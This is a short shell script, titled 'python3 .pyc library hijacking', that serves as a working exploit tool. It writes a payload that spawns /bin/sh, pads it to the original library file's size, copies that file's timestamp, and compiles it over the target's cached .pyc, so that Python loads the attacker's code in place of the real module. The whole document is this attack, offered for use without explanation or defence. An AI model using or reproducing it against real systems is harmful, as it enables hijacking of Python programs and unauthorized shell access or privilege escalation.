#!/bin/sh
# python3 .pyc library hijacking

die() {
    printf "%s\n" "python3 .pyc library hijacking" \
	   "sh ${0} [LIB].py [LIB].pyc" \
	   "- check req pyc file name w/ python3 -v script.py" \
	   "e.g., sh ${0} /path/to/file.py /path/to/__pycache__/file.cpython-312.pyc"
    exit 1
}

[ "$#" -lt 2 ] && die

ORIG_SRC="${1}"
MAL_SRC=$(mktemp)
TARGET_PYC="${2}"

printf "%s\n" "origsrc: ${ORIG_SRC}" "malsrc: ${MAL_SRC}"

orig_size=$(wc -c < "${ORIG_SRC}") || { echo "ERR: origsrc not found"; exit 1; }

cat > "$MAL_SRC" << 'EOF'
import os
os.system('/bin/sh')
EOF

# pad
current_size=$(wc -c < "$MAL_SRC")
padding_A=$((orig_size - current_size - 2))
[ "$padding_A" -ge 0 ] && {
    printf '\n#%*s' "$padding_A" '' | tr ' ' 'A' >> "$MAL_SRC"
} || {
    echo "ERR: malicious source is too large, make it shorter"
    exit 1
}

touch -r "${ORIG_SRC}" "${MAL_SRC}"

python3 -c "import py_compile, sys; py_compile.compile('${MAL_SRC}', cfile='${TARGET_PYC}', doraise=True)" || {
    echo "ERR: compilation failed"
    exit 1
}
ls -l "${ORIG_SRC}" "${MAL_SRC}"
echo "INF: ${TARGET_PYC} hijacked"

